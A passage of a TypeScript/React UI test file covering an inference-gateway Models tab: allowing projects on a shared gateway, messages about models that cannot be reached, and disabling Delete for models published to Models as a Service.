  const blocked = (gw: InferenceGatewayState): InferenceGatewayState => ({ ...listed(gw, ["dev"]), notAllowedModels: ["team/granite"], notAllowedModelProjects: ["team"] });

  it("Set up in an unlisted project proceeds either way: how the model is reached decides (the tab's choice says why a gateway cannot be used)", () => {
    expect(modelsState(status({ inferenceGateway: listed(gateway, []) }), "dev", ["dev"]).next).toMatchObject({ kind: "set-up", reason: null });
    const foreign = modelsState(status({ inferenceGateway: listed({ ...gateway, managedByTool: false }, ["other"]) }), "dev", ["dev"]);
    expect(foreign.next).toMatchObject({ kind: "set-up", reason: null });
    expect(modelsState(status({ inferenceGateway: { ...gateway, managedByTool: false, allProjectsAllowed: true } }), "dev", ["dev"]).next).toMatchObject({ reason: null });
  });

  it("the Overview's Models row: a model the gateway does not allow needs attention, with Allow as the next step", () => {
    const s = modelsState(status({ inferenceGateway: blocked(gateway), models: modelsStatus({ items: [model("dev")] }) }), null, ["dev", "team"]);
    expect(s).toMatchObject({ status: "needs-attention", label: "team/granite can't be reached", project: "team",
      next: { kind: "set-up", label: "Allow team", setup: [{ kind: "allow-gateway-project", project: "team" }], reason: null } });
    // Someone else's gateway: not this tool's to change.
    expect(modelsState(status({ inferenceGateway: blocked({ ...gateway, managedByTool: false }) }), null, ["team"]).next).not.toMatchObject({ label: "Allow team" });
  });

  it("the Models tab lists the allowed projects, says which model cannot be reached, and Allow adds its project", async () => {
    const api = stubApi({
      "/api/resources/status": status({ inferenceGateway: blocked(gateway), models: modelsStatus({ items: [model("dev")] }) }),
      "/api/resources/projects": { projects: ["dev", "team"] },
      "POST /api/resources/models/stream": sse({ step: "operation_complete", status: "success", message: "done", elapsedMs: 1 }),
    });
    renderAt("/test-resources?tab=models&project=dev");
    const gw = await screen.findByRole("listitem", { name: "Inference gateway" });
    const row = within(gw).getByText("Projects allowed on the gateway").closest("div")!.parentElement!;
    expect(within(row).getByText("dev")).toBeInTheDocument();
    expect(within(row).getByText("openshift-ingress")).toBeInTheDocument();
    expect(within(gw).getByText(/Allow only a project you trust: anyone who can edit team can then attach routes to this shared gateway/)).toBeInTheDocument();
    expect(within(gw).getByText("team/granite can't be reached: its project isn't allowed on the inference gateway")).toBeInTheDocument();
    fireEvent.click(within(gw).getByRole("button", { name: "Allow team" }));
    const dialog = await screen.findByRole("dialog", { name: /Allow team on the inference gateway\?/ });
    expect(within(dialog).getByText(/is added to the projects both listeners allow/)).toBeInTheDocument();
    fireEvent.click(within(dialog).getByRole("button", { name: "Allow" }));
    await screen.findByRole("dialog", { name: "Allow team on the inference gateway" });
    expect(api.bodies["POST /api/resources/models/stream"]).toEqual([{ action: "allow", project: "team" }]);
  });

  it("someone else's gateway: the same model is named with RHOAI's documented step, and nothing is offered", async () => {
    stubApi({ "/api/resources/status": status({ inferenceGateway: blocked({ ...gateway, managedByTool: false }) }), "/api/resources/projects": { projects: ["dev"] } });
    renderAt("/test-resources?tab=models&project=dev");
    const gw = await screen.findByRole("listitem", { name: "Inference gateway" });
    expect(within(gw).getByText("team/granite can't be reached: its project isn't allowed on the inference gateway")).toBeInTheDocument();
    expect(within(gw).getByText(/A cluster admin adds team to the projects the Gateway's listeners allow/)).toBeInTheDocument();
    expect(within(gw).queryByRole("button", { name: "Allow team" })).toBeNull();
  });

  it("a model setup behind this tool's gateway says that it adds the project to the list", () => {
    const spec = modelsConfirm({ kind: "setup-models", gateway: false, project: "team", model: "qwen35-0-8b" }, status({ inferenceGateway: listed(gateway, ["dev"]) }));
    render(<>{spec?.changes?.map((c, i) => <div key={i}>{c}</div>)}</>);
    expect(screen.getByText(/is added to the projects it allows, before the model is created/)).toBeInTheDocument();
  });

  it("Allow runs as a gateway change with its own steps", () => {
    expect(modelsSteps({ kind: "allow-gateway-project", project: "team" }).map((s) => s.id)).toEqual(["check", "gateway"]);
  });
});

// rc.2 A3: Delete model refuses a model published on the MaaS tab; the
// status carries that reason, and the menu item says it.
describe("Models tab: Delete model of a model published to MaaS", () => {
  const why = "qwen35-0-8b in dev is published to Models as a Service. Unpublish it on the MaaS tab first.";
  const open = async (over: Partial<ModelState>) => {
    stubApi({
      "/api/resources/status": status({ inferenceGateway: gateway, models: modelsStatus({ items: [model("dev", over)] }) }),
      "/api/resources/projects": { projects: ["dev"] },
    });
    renderAt("/test-resources?tab=models&project=dev");
    const part = await screen.findByRole("listitem", { name: "Qwen3.5 0.8B (CPU)" });
    fireEvent.click(within(part).getByRole("button", { name: "Qwen3.5 0.8B (CPU) actions" }));
    return screen.findByRole("menuitem", { name: /Delete model/ });
  };

  it("is disabled with the server's reason", async () => {
    const item = await open({ exposure: "maas", maasPublished: true, teardownBlockedReason: why });
    expect(item).toHaveAttribute("aria-disabled", "true");
    expect(item).toHaveTextContent(why);
  });

  it("stays offered for a model set up through MaaS only (its teardown unpublishes it)", async () => {
    const item = await open({ exposure: "maas", maasPublished: true, maasOnlySetup: true });
    expect(item).not.toHaveAttribute("aria-disabled", "true");
  });
});
